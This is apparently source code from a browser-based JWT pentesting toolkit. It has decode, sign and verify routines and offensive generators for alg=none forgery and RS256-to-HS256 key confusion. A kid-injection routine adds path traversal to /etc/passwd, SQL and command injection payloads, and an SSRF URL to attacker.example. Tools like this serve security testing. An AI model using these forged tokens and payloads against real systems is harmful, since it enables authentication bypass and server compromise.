/**
 * JWT pentester toolset. Browser-only (Web Crypto API, btoa/atob, TextEncoder).
 * No Node-only APIs. No external dependencies.
 *
 * Decode / sign / verify plus offensive tooling (alg=none, HS/RS confusion,
 * kid injection, jwk/jku injection, HMAC secret cracking, claim tampering).
 *
 * Supported sign/verify algorithms:
 *   HS256 / HS384 / HS512   (HMAC)
 *   RS256 / RS384 / RS512   (RSASSA-PKCS1-v1_5, PEM key)
 *   PS256 / PS384 / PS512   (RSA-PSS, PEM key)
 *   ES256 / ES384           (ECDSA P-256 / P-384, PEM key)
 *   none                    (unsigned)
 */

import { hmac } from '@noble/hashes/hmac.js';
import { sha256, sha384, sha512 } from '@noble/hashes/sha2.js';
import { resolveWordlist, getBuiltinWordlistText } from '../passwordCracking/wordlists.js';
import { loadRsaKey, importRsaWebCrypto, rsaToPem } from '../crypto/keyLoader.js';
import { loadFamilyKey } from '../crypto/keyFamilies.js';
import { bytesUnlessDefault } from '../crypto/paramBytes.js';
import { trimEndSet, trimEndWhitespace } from '../util/trimEnd.js';

// ---------------------------------------------------------------------------
// base64 / base64url helpers (padding tolerant, never throw on our own calls)
// ---------------------------------------------------------------------------

function bytesToBinary(bytes) {
  let binary = '';
  for (let i = 0; i < bytes.length; i++) binary += String.fromCharCode(bytes[i]);
  return binary;
}

/** Encode bytes (Uint8Array|ArrayBuffer) to base64url without padding. */
function toBase64Url(buffer) {
  const bytes = buffer instanceof ArrayBuffer ? new Uint8Array(buffer) : buffer;
  return btoa(bytesToBinary(bytes))
    .replace(/\+/g, '-')
    .replace(/\//g, '_')
    .replace(/=+$/, '');
}

/** Decode a base64url string to Uint8Array. Tolerant of missing padding. */
function fromBase64Url(str) {
  let base64 = String(str).replace(/-/g, '+').replace(/_/g, '/').replace(/\s+/g, '');
  while (base64.length % 4 !== 0) base64 += '=';
  const binary = atob(base64);
  const bytes = new Uint8Array(binary.length);
  for (let i = 0; i < binary.length; i++) bytes[i] = binary.charCodeAt(i);
  return bytes;
}

/** Decode standard base64 (with +/ and =) to Uint8Array. */
function base64ToBytes(b64) {
  const clean = String(b64).replace(/\s+/g, '');
  const binary = atob(clean);
  const bytes = new Uint8Array(binary.length);
  for (let i = 0; i < binary.length; i++) bytes[i] = binary.charCodeAt(i);
  return bytes;
}

function stringToBytes(str) {
  return new TextEncoder().encode(str);
}

// HMAC secret: text (UTF-8), or bytes read per the Secret format select (HS* only)
function hmacKeyBytes(k) {
  return k instanceof Uint8Array ? k : stringToBytes(k);
}

function bytesToString(bytes) {
  return new TextDecoder().decode(bytes);
}

function b64urlJson(obj) {
  return toBase64Url(stringToBytes(JSON.stringify(obj)));
}

// The user's JSON text without insignificant whitespace, everything else
// byte for byte (key order, number spelling, escapes, duplicate keys).
function compactJsonText(text) {
  const s = String(text);
  let out = '';
  for (let i = 0; i < s.length; i++) {
    const c = s[i];
    if (c === '"') {
      let j = i + 1;
      while (j < s.length && s[j] !== '"') j += s[j] === '\\' ? 2 : 1;
      out += s.slice(i, j + 1);
      i = j;
    } else if (c !== ' ' && c !== '\t' && c !== '\n' && c !== '\r') out += c;
  }
  return out;
}

// Top-level members of a compact JSON object text: [{ key, vStart, vEnd }].
function topLevelMembers(c) {
  const members = [];
  let i = 1;
  const skipString = (k) => { k++; while (k < c.length && c[k] !== '"') k += c[k] === '\\' ? 2 : 1; return k + 1; };
  while (i < c.length - 1) {
    if (c[i] === ',') { i++; continue; }
    const kEnd = skipString(i);
    const key = JSON.parse(c.slice(i, kEnd));
    const vStart = kEnd + 1; // skip ':'
    let k = vStart, depth = 0;
    while (k < c.length) {
      const ch = c[k];
      if (ch === '"') { k = skipString(k); continue; }
      if (ch === '{' || ch === '[') depth++;
      else if (ch === '}' || ch === ']') { if (depth === 0) break; depth--; }
      else if (ch === ',' && depth === 0) break;
      k++;
    }
    members.push({ key, vStart, vEnd: k });
    i = k;
  }
  return members;
}

// Set a top-level member in a compact JSON object text: replaced in place
// when present (every occurrence), appended at the end when missing.
function setJsonMember(c, key, valueJson, onlyIfMissing = false) {
  const hits = topLevelMembers(c).filter((m) => m.key === key);
  if (hits.length) {
    if (onlyIfMissing) return c;
    for (const m of hits.reverse()) c = c.slice(0, m.vStart) + valueJson + c.slice(m.vEnd);
    return c;
  }
  const member = `${JSON.stringify(key)}:${valueJson}`;
  return c === '{}' ? `{${member}}` : `${c.slice(0, -1)},${member}}`;
}

function b64urlText(text) {
  return toBase64Url(stringToBytes(text));
}

// ---------------------------------------------------------------------------
// Algorithm descriptors
// ---------------------------------------------------------------------------

const HMAC_HASH = { HS256: 'SHA-256', HS384: 'SHA-384', HS512: 'SHA-512' };
const RSA_HASH = { RS256: 'SHA-256', RS384: 'SHA-384', RS512: 'SHA-512' };
const PSS_HASH = { PS256: 'SHA-256', PS384: 'SHA-384', PS512: 'SHA-512' };
const PSS_SALT = { PS256: 32, PS384: 48, PS512: 64 };
const EC_PARAMS = {
  ES256: { namedCurve: 'P-256', hash: 'SHA-256' },
  ES384: { namedCurve: 'P-384', hash: 'SHA-384' },
  ES512: { namedCurve: 'P-521', hash: 'SHA-512' },
  ES256K: { namedCurve: 'secp256k1', hash: 'SHA-256' },
};

const SUPPORTED_ALGS = [
  'HS256', 'HS384', 'HS512',
  'RS256', 'RS384', 'RS512',
  'PS256', 'PS384', 'PS512',
  'ES256', 'ES384', 'ES512', 'ES256K',
  'EDDSA',
  'none',
];
// JOSE spelling of the algorithm names normalizeAlg upper-cases
const JOSE_NAME = { EDDSA: 'EdDSA' };

// ES* and EdDSA through the shared key loader + @noble (any key form: PEM,
// SEC1, JWK, OpenSSH, raw, keygen output). ES* signatures are raw r||s.
const EC_NOBLE = { 'P-256': () => import('@noble/curves/nist.js').then((m) => m.p256), 'P-384': () => import('@noble/curves/nist.js').then((m) => m.p384), 'P-521': () => import('@noble/curves/nist.js').then((m) => m.p521), secp256k1: () => import('@noble/curves/secp256k1.js').then((m) => m.secp256k1) };
const SHA = { 'SHA-256': sha256, 'SHA-384': sha384, 'SHA-512': sha512 };
async function nobleSign(alg, signingInput, keyMaterial, passphrase) {
  if (alg === 'EDDSA') {
    const k = await loadFamilyKey(keyMaterial, { family: 'ed25519', need: 'private', passphrase, opName: 'EdDSA signing' });
    const { ed25519 } = await import('@noble/curves/ed25519.js');
    return toBase64Url(ed25519.sign(stringToBytes(signingInput), k.sk));
  }
  const P = EC_PARAMS[alg];
  const k = await loadFamilyKey(keyMaterial, { family: 'ec', need: 'private', curve: P.namedCurve, passphrase, opName: `${alg} signing` });
  if (k.curve !== P.namedCurve) throw new Error(`${alg} needs a ${P.namedCurve} key; this key is on ${k.curve}`);
  const C = await EC_NOBLE[P.namedCurve]();
  return toBase64Url(C.sign(SHA[P.hash](stringToBytes(signingInput)), k.sk, { prehash: false }));
}
async function nobleVerify(alg, signingInput, sigB64u, keyMaterial) {
  const sig = fromBase64Url(sigB64u);
  if (alg === 'EDDSA') {
    let k;
    try { k = await loadFamilyKey(keyMaterial, { family: 'ed25519', need: 'public', opName: 'EdDSA verification' }); }
    catch (e) {
      // EdDSA also covers Ed448 (RFC 8037)
      let k448; try { k448 = await loadFamilyKey(keyMaterial, { family: 'ed448', need: 'public', opName: 'EdDSA verification' }); } catch { throw e; }
      const { ed448 } = await import('@noble/curves/ed448.js');
      try { return ed448.verify(sig, stringToBytes(signingInput), k448.pk); } catch { return false; }
    }
    const { ed25519 } = await import('@noble/curves/ed25519.js');
    try { return ed25519.verify(sig, stringToBytes(signingInput), k.pk); } catch { return false; }
  }
  const P = EC_PARAMS[alg];
  const k = await loadFamilyKey(keyMaterial, { family: 'ec', need: 'public', curve: P.namedCurve, opName: `${alg} verification` });
  if (k.curve !== P.namedCurve) throw new Error(`${alg} needs a ${P.namedCurve} key; this key is on ${k.curve}`);
  const C = await EC_NOBLE[P.namedCurve]();
  try { return C.verify(sig, SHA[P.hash](stringToBytes(signingInput)), k.pk, { prehash: false, lowS: false }); } catch { return false; }
}

function normalizeAlg(algorithm) {
  const raw = String(algorithm || '').trim();
  if (/^none$/i.test(raw)) return 'none';
  return raw.toUpperCase();
}

// ---------------------------------------------------------------------------
// PEM handling
// ---------------------------------------------------------------------------

function looksLikePem(str) {
  return typeof str === 'string' && /-----BEGIN [^-]+-----/.test(str);
}

/**
 * Parse a PEM block into DER bytes plus its format info.
 * Supports PKCS#8 ("PRIVATE KEY") and SPKI ("PUBLIC KEY") only, which is what
 * Web Crypto importKey accepts. PKCS#1 / SEC1 keys are rejected with a clear
 * error so the caller can convert them.
 */
function parsePem(pem) {
  const m = String(pem).match(/-----BEGIN ([^-]+)-----([\s\S]*?)-----END [^-]+-----/);
  if (!m) throw new Error('Invalid PEM: no BEGIN/END block found');
  const label = m[1].trim().toUpperCase();
  const der = base64ToBytes(m[2]);

  if (label === 'PRIVATE KEY') return { der, format: 'pkcs8', visibility: 'private' };
  if (label === 'PUBLIC KEY') return { der, format: 'spki', visibility: 'public' };
  if (label === 'RSA PRIVATE KEY') {
    throw new Error('PKCS#1 RSA private key not supported by Web Crypto. Convert to PKCS#8: openssl pkcs8 -topk8 -nocrypt -in key.pem');
  }
  if (label === 'EC PRIVATE KEY') {
    throw new Error('SEC1 EC private key not supported by Web Crypto. Convert to PKCS#8: openssl pkcs8 -topk8 -nocrypt -in key.pem');
  }
  if (label === 'RSA PUBLIC KEY') {
    throw new Error('PKCS#1 RSA public key not supported by Web Crypto. Convert to SPKI: openssl rsa -pubin -RSAPublicKey_in -in key.pem -pubout');
  }
  throw new Error(`Unsupported PEM type: ${label}`);
}

async function importSigningKey(alg, keyMaterial, passphrase = '') {
  if (RSA_HASH[alg] || PSS_HASH[alg]) {
    // Any RSA key form (PEM PKCS#1/PKCS#8, encrypted PEM, JWK, OpenSSH, DER, the
    // Generate RSA Key Pair output ...) via the shared loader.
    const k = await loadRsaKey(keyMaterial, { need: 'private', passphrase, opName: `${alg} signing` });
    return importRsaWebCrypto(k, RSA_HASH[alg] ? 'RSASSA-PKCS1-v1_5' : 'RSA-PSS', RSA_HASH[alg] || PSS_HASH[alg], ['sign']);
  }
  if (HMAC_HASH[alg]) {
    if (!keyMaterial) throw new Error(`${alg} signing requires a non-empty secret`);
    return crypto.subtle.importKey('raw', hmacKeyBytes(keyMaterial),
      { name: 'HMAC', hash: HMAC_HASH[alg] }, false, ['sign']);
  }
  const { der, format, visibility } = parsePem(keyMaterial);
  if (visibility !== 'private') throw new Error(`${alg} signing requires a PRIVATE key (PKCS#8 PEM)`);
  if (RSA_HASH[alg]) {
    return crypto.subtle.importKey(format, der,
      { name: 'RSASSA-PKCS1-v1_5', hash: RSA_HASH[alg] }, false, ['sign']);
  }
  if (PSS_HASH[alg]) {
    return crypto.subtle.importKey(format, der,
      { name: 'RSA-PSS', hash: PSS_HASH[alg] }, false, ['sign']);
  }
  if (EC_PARAMS[alg]) {
    return crypto.subtle.importKey(format, der,
      { name: 'ECDSA', namedCurve: EC_PARAMS[alg].namedCurve }, false, ['sign']);
  }
  throw new Error(`Unsupported signing algorithm: ${alg}`);
}

async function importVerifyKey(alg, keyMaterial) {
  if (RSA_HASH[alg] || PSS_HASH[alg]) {
    const k = await loadRsaKey(keyMaterial, { need: 'public', opName: `${alg} verification` });
    return importRsaWebCrypto(k, RSA_HASH[alg] ? 'RSASSA-PKCS1-v1_5' : 'RSA-PSS', RSA_HASH[alg] || PSS_HASH[alg], ['verify']);
  }
  if (HMAC_HASH[alg]) {
    if (!keyMaterial) throw new Error(`${alg} verification requires a non-empty secret`);
    return crypto.subtle.importKey('raw', hmacKeyBytes(keyMaterial),
      { name: 'HMAC', hash: HMAC_HASH[alg] }, false, ['verify']);
  }
  const { der, format, visibility } = parsePem(keyMaterial);
  if (visibility !== 'public') throw new Error(`${alg} verification requires a PUBLIC key (SPKI PEM)`);
  if (RSA_HASH[alg]) {
    return crypto.subtle.importKey(format, der,
      { name: 'RSASSA-PKCS1-v1_5', hash: RSA_HASH[alg] }, false, ['verify']);
  }
  if (PSS_HASH[alg]) {
    return crypto.subtle.importKey(format, der,
      { name: 'RSA-PSS', hash: PSS_HASH[alg] }, false, ['verify']);
  }
  if (EC_PARAMS[alg]) {
    return crypto.subtle.importKey(format, der,
      { name: 'ECDSA', namedCurve: EC_PARAMS[alg].namedCurve }, false, ['verify']);
  }
  throw new Error(`Unsupported verification algorithm: ${alg}`);
}

function signAlgParams(alg) {
  if (HMAC_HASH[alg]) return { name: 'HMAC' };
  if (RSA_HASH[alg]) return { name: 'RSASSA-PKCS1-v1_5' };
  if (PSS_HASH[alg]) return { name: 'RSA-PSS', saltLength: PSS_SALT[alg] };
  if (EC_PARAMS[alg]) return { name: 'ECDSA', hash: EC_PARAMS[alg].hash };
  throw new Error(`Unsupported algorithm: ${alg}`);
}

const NOBLE_HASH = { HS256: sha256, HS384: sha384, HS512: sha512 };

/**
 * HMAC sign via @noble/hashes. Unlike Web Crypto this permits a zero-length key,
 * which the "/dev/null" kid attack specifically requires.
 */
function hmacSignB64url(alg, keyStr, signingInput) {
  const h = NOBLE_HASH[alg];
  if (!h) throw new Error(`Not an HMAC algorithm: ${alg}`);
  return toBase64Url(hmac(h, stringToBytes(keyStr), stringToBytes(signingInput)));
}

/** Produce the base64url signature for a signing input with a PEM/secret key. */
async function computeSignature(alg, signingInput, keyMaterial, passphrase = '') {
  if (alg === 'none') return '';
  if (EC_PARAMS[alg] || alg === 'EDDSA') return nobleSign(alg, signingInput, keyMaterial, passphrase);
  const key = await importSigningKey(alg, keyMaterial, passphrase);
  const sig = await crypto.subtle.sign(signAlgParams(alg), key, stringToBytes(signingInput));
  return toBase64Url(sig);
}

// ---------------------------------------------------------------------------
// Low level decode (safe) - returns raw pieces, never throws on bad base64
// ---------------------------------------------------------------------------

function safeDecodeSegment(seg) {
  try {
    const text = bytesToString(fromBase64Url(seg));
    try {
      return { ok: true, json: JSON.parse(text), text };
    } catch {
      return { ok: false, text, error: 'not valid JSON' };
    }
  } catch {
    return { ok: false, text: null, error: 'not valid base64url' };
  }
}

function formatClaimTime(label, value, now) {
  if (typeof value !== 'number') return `  ${label}: ${JSON.stringify(value)} (not a numeric timestamp)`;
  const date = new Date(value * 1000);
  const iso = isNaN(date.getTime()) ? 'invalid date' : date.toISOString();
  let note = '';
  if (label === 'exp') note = value < now ? '  [EXPIRED]' : '  (valid)';
  else if (label === 'nbf') note = value > now ? '  [NOT YET VALID]' : '  (active)';
  return `  ${label}: ${value} -> ${iso}${note}`;
}

// ---------------------------------------------------------------------------
// jwt_decode
// ---------------------------------------------------------------------------

/**
 * Decode a JWT without verifying. Returns a human readable report.
 * Never throws on attacker controlled input - malformed structure is reported.
 */
export function jwtDecode(input) {
  const token = String(input == null ? '' : input).trim();
  if (!token) return 'Error: no token provided';

  const parts = token.split('.');
  const out = [];
  out.push('=== JWT DECODE (signature NOT verified) ===');
  out.push(`Segments: ${parts.length} (${parts.length === 3 ? 'ok: header.payload.signature' : parts.length === 2 ? 'unsigned / 2 segments' : 'MALFORMED - expected 3'})`);
  out.push('');

  // Header
  const h = safeDecodeSegment(parts[0] || '');
  out.push('--- HEADER ---');
  if (h.ok) {
    out.push(JSON.stringify(h.json, null, 2));
    if (h.json && h.json.alg) out.push(`alg: ${h.json.alg}${/^none$/i.test(h.json.alg) ? '  [!] alg=none - signature not checked by design' : ''}`);
    if (h.json && h.json.kid) out.push(`kid: ${h.json.kid}`);
    if (h.json && h.json.jku) out.push(`jku: ${h.json.jku}  [!] remote key URL - verify it is trusted`);
    if (h.json && h.json.jwk) out.push('jwk: embedded public key present  [!] self-contained key - do not trust blindly');
  } else {
    out.push(`[malformed header: ${h.error}]`);
    if (h.text != null) out.push(`raw: ${h.text}`);
  }
  out.push('');

  // Payload
  const p = safeDecodeSegment(parts[1] || '');
  out.push('--- PAYLOAD ---');
  if (p.ok) {
    out.push(JSON.stringify(p.json, null, 2));
    const now = Math.floor(Date.now() / 1000);
    const claims = p.json || {};
    const timeLines = [];
    if ('iat' in claims) timeLines.push(formatClaimTime('iat', claims.iat, now));
    if ('nbf' in claims) timeLines.push(formatClaimTime('nbf', claims.nbf, now));
    if ('exp' in claims) timeLines.push(formatClaimTime('exp', claims.exp, now));
    if (timeLines.length) {
      out.push('');
      out.push('Timestamp claims (UTC):');
      out.push(...timeLines);
    }
  } else {
    out.push(`[malformed payload: ${p.error}]`);
    if (p.text != null) out.push(`raw: ${p.text}`);
  }
  out.push('');

  // Signature
  out.push('--- SIGNATURE (base64url, raw) ---');
  out.push(parts[2] != null && parts[2] !== '' ? parts[2] : '(empty - unsigned token)');

  return out.join('\n');
}

/** Internal: decode header+payload to objects, throws on structural failure. */
function decodeToObjects(token) {
  const parts = String(token).trim().split('.');
  if (parts.length < 2) throw new Error('Invalid JWT: expected at least header.payload');
  const h = safeDecodeSegment(parts[0]);
  const p = safeDecodeSegment(parts[1]);
  if (!h.ok) throw new Error(`Invalid JWT header: ${h.error}`);
  if (!p.ok) throw new Error(`Invalid JWT payload: ${p.error}`);
  return { header: h.json, payload: p.json, parts };
}

// ---------------------------------------------------------------------------
// jwt_sign
// ---------------------------------------------------------------------------

/**
 * Build and sign a JWT.
 * @param {string|object} input      Payload as JSON string or object (empty -> {}).
 * @param {string} secret            HMAC secret, or PEM private key for RS/PS/ES.
 * @param {string} [algorithm]       HS256/384/512, RS*, PS*, ES256/384, or "none".
 * @param {string} [customHeader]    Optional JSON object merged into the header
 *                                   (set kid, jku, jwk, typ, cty ...). alg from the
 *                                   algorithm argument takes precedence.
 * @returns {Promise<string>} Compact JWS.
 */
export async function jwtSign(input, secret = '', algorithm = 'HS256', customHeader = '', keyPassphrase = '', secretFormat = 'text') {
  const alg = normalizeAlg(algorithm);
  if (HMAC_HASH[alg]) secret = bytesUnlessDefault(secret, secretFormat, 'text', 'Secret');
  if (!SUPPORTED_ALGS.includes(alg)) {
    throw new Error(`Unsupported algorithm: ${algorithm}. Supported: ${SUPPORTED_ALGS.join(', ')}`);
  }

  // Payload and header segments carry the user's JSON exactly (compacted):
  // JSON.parse only validates, so key order and spelling are never changed.
  let payloadText;
  const rawPayload = input == null ? '' : input;
  if (typeof rawPayload === 'object') {
    payloadText = JSON.stringify(rawPayload);
  } else {
    const s = String(rawPayload).trim();
    if (!s) payloadText = '{}';
    else {
      try { JSON.parse(s); }
      catch { throw new Error('Payload must be a JSON object (or empty)'); }
      payloadText = compactJsonText(s);
    }
  }

  const joseAlg = JOSE_NAME[alg] || alg;
  let headerText;
  if (customHeader && String(customHeader).trim()) {
    let extraHeader;
    try { extraHeader = JSON.parse(customHeader); }
    catch { throw new Error('customHeader must be valid JSON'); }
    if (!extraHeader || typeof extraHeader !== 'object' || Array.isArray(extraHeader)) throw new Error('customHeader must be a JSON object');
    // The user's header text as given (compacted): alg is set in place
    // (Algorithm wins), alg and typ are appended only when missing.
    headerText = compactJsonText(String(customHeader).trim());
    headerText = setJsonMember(headerText, 'alg', JSON.stringify(joseAlg));
    headerText = setJsonMember(headerText, 'typ', '"JWT"', true);
  } else {
    headerText = JSON.stringify({ alg: joseAlg, typ: 'JWT' }); // jwt.io / PyJWT order
  }
  const signingInput = `${b64urlText(headerText)}.${b64urlText(payloadText)}`;
  const signature = await computeSignature(alg, signingInput, secret, keyPassphrase);
  return `${signingInput}.${signature}`;
}

// ---------------------------------------------------------------------------
// jwt_verify
// ---------------------------------------------------------------------------

// JWKS key selection (RFC 7515 4.1.4 / RFC 7517): returns null when the key
// text is not a JWKS, else { candidates: [{ material, label }], notes, kidMiss }.
// A key whose kid equals the header kid is the only candidate (strict, like a
// real verifier); with no kid match every key compatible with alg is tried.
function jwkFits(k, alg) {
  if (!k || typeof k !== 'object') return false;
  if (k.use && k.use !== 'sig') return false;
  if (Array.isArray(k.key_ops) && !k.key_ops.includes('verify')) return false;
  if (k.alg && normalizeAlg(k.alg) !== alg) return false;
  if (HMAC_HASH[alg]) return k.kty === 'oct';
  if (RSA_HASH[alg] || PSS_HASH[alg]) return k.kty === 'RSA';
  if (EC_PARAMS[alg]) return k.kty === 'EC' && k.crv === EC_PARAMS[alg].namedCurve;
  if (alg === 'EDDSA') return k.kty === 'OKP' && (k.crv === 'Ed25519' || k.crv === 'Ed448');
  return false;
}
function jwkLabel(k, i, n) {
  return `${k.kid !== undefined ? `kid=${k.kid}` : `#${i + 1}`} (${k.kty}${k.crv ? ' ' + k.crv : ''}, key ${i + 1} of ${n})`;
}
function jwkMaterial(k) {
  if (k.kty === 'oct') return fromBase64Url(k.k || '');
  return JSON.stringify(k);
}
function jwksSelect(secret, header, alg) {
  if (typeof secret !== 'string' || !/^\s*\{/.test(secret)) return null;
  let j; try { j = JSON.parse(secret); } catch { return null; }
  if (!j || !Array.isArray(j.keys)) return null;
  const keys = j.keys; const n = keys.length;
  const notes = [`Key: JWKS with ${n} key(s)`];
  const kid = header && header.kid;
  const all = keys.map((k, i) => ({ k, i }));
  if (kid !== undefined) {
    const byKid = all.filter(({ k }) => k && k.kid === kid);
    if (byKid.length) {
      const fit = byKid.filter(({ k }) => jwkFits(k, alg));
      if (!fit.length) notes.push(`kid=${kid} matches a key that does not fit ${header.alg}`);
      else notes.push(`Key selected by kid=${kid}`);
      return { notes, kidMiss: false, candidates: fit.map(({ k, i }) => ({ material: jwkMaterial(k), label: jwkLabel(k, i, n) })) };
    }
    notes.push(`No key with kid=${kid}; trying the keys compatible with ${header.alg}`);
  } else notes.push(`Token has no kid; trying the keys compatible with ${header.alg}`);
  const fit = all.filter(({ k }) => jwkFits(k, alg));
  return { notes, kidMiss: kid !== undefined, candidates: fit.map(({ k, i }) => ({ material: jwkMaterial(k), label: jwkLabel(k, i, n) })) };
}

/**
 * Verify a JWT signature and validate standard claims.
 * @param {string} input   The token.
 * @param {string} secret  HMAC secret, or PEM public key (SPKI) for RS/PS/ES.
 * @returns {Promise<string>} Human readable report.
 */
export async function jwtVerify(input, secret = '', secretFormat = 'text') {
  const token = String(input == null ? '' : input).trim();
  if (!token) return 'Error: no token provided';

  let header, payload, parts;
  try { ({ header, payload, parts } = decodeToObjects(token)); }
  catch (e) { return `INVALID - ${e.message}`; }

  const alg = normalizeAlg(header && header.alg);
  if (HMAC_HASH[alg]) secret = bytesUnlessDefault(secret, secretFormat, 'text', 'Secret');
  const out = [];
  out.push(`Algorithm (from token header): ${header.alg}`);

  // Signature verification
  if (alg === 'none') {
    out.push('Signature: alg=none - NO signature to verify.');
    out.push('VALID SIGNATURE: n/a (unsigned). [!] Reject alg=none in production.');
  } else if (!SUPPORTED_ALGS.includes(alg)) {
    out.push(`VALID SIGNATURE: UNKNOWN - unsupported algorithm "${header.alg}"`);
  } else if (parts.length !== 3 || !parts[2]) {
    out.push('VALID SIGNATURE: NO - missing signature segment');
  } else {
    const verifyWith = async (keyMaterial) => {
      if (EC_PARAMS[alg] || alg === 'EDDSA') return nobleVerify(alg, `${parts[0]}.${parts[1]}`, parts[2], keyMaterial);
      const key = await importVerifyKey(alg, keyMaterial);
      return crypto.subtle.verify(signAlgParams(alg), key, fromBase64Url(parts[2]), stringToBytes(`${parts[0]}.${parts[1]}`));
    };
    const set = jwksSelect(secret, header, alg);
    if (set) {
      out.push(...set.notes);
      if (!set.candidates.length) out.push(`VALID SIGNATURE: ERROR - no key in the JWKS fits ${header.alg}${set.kidMiss ? ` (no kid=${header.kid})` : ''}`);
      else {
        let hit = null; const errs = [];
        for (const c of set.candidates) {
          try { if (await verifyWith(c.material)) { hit = c; break; } } catch (e) { errs.push(`${c.label}: ${e.message}`); }
        }
        if (hit) out.push(`VALID SIGNATURE: YES (verified with key ${hit.label})`);
        else if (errs.length === set.candidates.length) out.push(`VALID SIGNATURE: ERROR - ${errs.join('; ')}`);
        else out.push(`VALID SIGNATURE: NO (tried ${set.candidates.map((c) => c.label).join(', ')})`);
      }
    } else {
      try {
        const ok = await verifyWith(secret);
        out.push(`VALID SIGNATURE: ${ok ? 'YES' : 'NO'}`);
      } catch (e) {
        out.push(`VALID SIGNATURE: ERROR - ${e.message}`);
      }
    }
  }

  // Claim validation
  const now = Math.floor(Date.now() / 1000);
  const claimNotes = [];
  if ('exp' in payload) claimNotes.push(typeof payload.exp === 'number'
    ? (payload.exp < now ? `exp: EXPIRED (${new Date(payload.exp * 1000).toISOString()})` : `exp: ok (${new Date(payload.exp * 1000).toISOString()})`)
    : 'exp: present but not numeric');
  if ('nbf' in payload) claimNotes.push(typeof payload.nbf === 'number'
    ? (payload.nbf > now ? `nbf: NOT YET VALID (${new Date(payload.nbf * 1000).toISOString()})` : `nbf: active (${new Date(payload.nbf * 1000).toISOString()})`)
    : 'nbf: present but not numeric');
  if ('iat' in payload) claimNotes.push(typeof payload.iat === 'number'
    ? `iat: ${new Date(payload.iat * 1000).toISOString()}`
    : 'iat: present but not numeric');

  out.push('');
  out.push('--- CLAIM VALIDATION ---');
  out.push(claimNotes.length ? claimNotes.map(c => `  ${c}`).join('\n') : '  (no exp/nbf/iat claims)');
  out.push('  Note: signature validity and claim validity are independent; a token can verify yet be expired.');
  out.push('');
  out.push('--- DECODED CLAIMS ---');
  out.push(JSON.stringify(payload, null, 2));

  return out.join('\n');
}

// ---------------------------------------------------------------------------
// Offensive tooling
// ---------------------------------------------------------------------------

/**
 * jwt_attack_none: strip signature and force alg=none in several casings.
 * Produces one forged token per casing variant.
 */
export function jwtAttackNone(input) {
  const token = String(input == null ? '' : input).trim();
  if (!token) return 'Error: no token provided';
  let header, payload;
  try { ({ header, payload } = decodeToObjects(token)); }
  catch (e) { return `Error: ${e.message}`; }

  const variants = ['none', 'None', 'NONE', 'nOnE', 'nonE'];
  const payloadB64 = b64urlJson(payload);
  const out = ['=== alg=none forgery (CVE-2015-9235 class) ==='];
  out.push('Original payload preserved; signature stripped. Try each against the target.');
  out.push('');
  for (const v of variants) {
    const h = { ...header, alg: v };
    const forged = `${b64urlJson(h)}.${payloadB64}.`;
    out.push(`[alg=${v}]`);
    out.push(forged);
    out.push('');
  }
  return out.join('\n').trimEnd();
}

/**
 * jwt_attack_alg_confusion: RS256 -> HS256 key confusion.
 * Re-signs the token with HS256 using the server's RSA PUBLIC key (PEM) as the
 * HMAC secret. If the target naively verifies with the same public key bytes it
 * will accept the forgery.
 */
export async function jwtAttackAlgConfusion(input, publicKey = '') {
  const token = String(input == null ? '' : input).trim();
  if (!token) return 'Error: no token provided';
  if (!publicKey || !String(publicKey).trim()) {
    return 'Error: provide the target RSA PUBLIC key (PEM) to use as the HMAC secret';
  }
  let header, payload;
  try { ({ header, payload } = decodeToObjects(token)); }
  catch (e) { return `Error: ${e.message}`; }

  // The HMAC secret is the EXACT public key bytes as the server would load them.
  // The canonical attack uses the PEM string (including header/footer + newlines).
  let pem = String(publicKey);
  let converted = '';
  // A single public-key PEM is used byte for byte. Anything else (JWK, OpenSSH
  // line, certificate, private key, key pair block ...) is converted to the
  // SPKI PEM a server would typically load.
  const pemBlocks = pem.match(/-----BEGIN ([A-Z ]+)-----/g) || [];
  if (!(pemBlocks.length === 1 && /BEGIN (RSA )?PUBLIC KEY/.test(pemBlocks[0]))) {
    try {
      const k = await loadRsaKey(pem, { need: 'public', opName: 'HS/RS confusion' });
      pem = rsaToPem(k) + '\n';
      converted = `Key given as ${k.format}; converted to SPKI PEM.`;
    } catch (e) { return `Error: ${e.message}`; }
  }
  const out = ['=== RS256 -> HS256 algorithm confusion (CVE-2016-5431 class) ==='];
  if (converted) out.push(converted);
  out.push(`Original alg: ${header.alg}`);
  out.push('Secret used = the RSA public key, HMAC-signed as HS256.');
  out.push('Two candidates: PEM as-is, and PEM trimmed of a trailing newline (servers differ).');
  out.push('');

  for (const [label, secret] of [['PEM verbatim', pem], ['PEM + trailing newline', pem.endsWith('\n') ? pem : pem + '\n'], ['PEM no trailing whitespace', trimEndWhitespace(pem)]]) {
    const h = { ...header, alg: 'HS256' };
    const signingInput = `${b64urlJson(h)}.${b64urlJson(payload)}`;
    const sig = await computeSignature('HS256', signingInput, secret);
    out.push(`[${label}]`);
    out.push(`${signingInput}.${sig}`);
    out.push('');
  }
  return out.join('\n').trimEnd();
}

/**
 * jwt_attack_kid_injection: generate candidate tokens with malicious kid headers
 * (path traversal, SQLi, command injection, well-known file). Each token is
 * HS256-signed with a predictable/empty secret so a mis-handled kid lookup that
 * resolves to attacker-controlled or empty key material will verify.
 */
export async function jwtAttackKidInjection(input, secret = '') {
  const token = String(input == null ? '' : input).trim();
  if (!token) return 'Error: no token provided';
  let header, payload;
  try { ({ header, payload } = decodeToObjects(token)); }
  catch (e) { return `Error: ${e.message}`; }

  const sec = String(secret || '');
  const kids = [
    { kid: '../../../../../../dev/null', note: 'path traversal -> empty file (sign with empty secret)' },
    { kid: '/dev/null', note: 'absolute path -> empty file' },
    { kid: '../../../../../../etc/passwd', note: 'path traversal to known file' },
    { kid: "key' OR '1'='1", note: 'SQLi in kid lookup' },
    { kid: "1' UNION SELECT 'attacker-secret'-- -", note: 'SQLi returning chosen key' },
    { kid: 'key;id;', note: 'command injection' },
    { kid: '|cat /etc/passwd', note: 'command injection (pipe)' },
    { kid: 'http://attacker.example/key', note: 'SSRF / remote key fetch' },
  ];

  const out = ['=== kid header injection candidates ==='];
  out.push('Entries signed HS256. For /dev/null the secret is empty; others use the provided secret (default empty).');
  out.push('');
  for (const { kid, note } of kids) {
    const useEmpty = /dev\/null/.test(kid);
    const h = { ...header, alg: 'HS256', kid };
    const signingInput = `${b64urlJson(h)}.${b64urlJson(payload)}`;
    // noble HMAC so the empty-key (/dev/null) case can be produced too.
    const sig = hmacSignB64url('HS256', useEmpty ? '' : sec, signingInput);
    out.push(`[kid: ${kid}]  (${note})`);
    out.push(`${signingInput}.${sig}`);
    out.push('');
  }
  return out.join('\n').trimEnd();
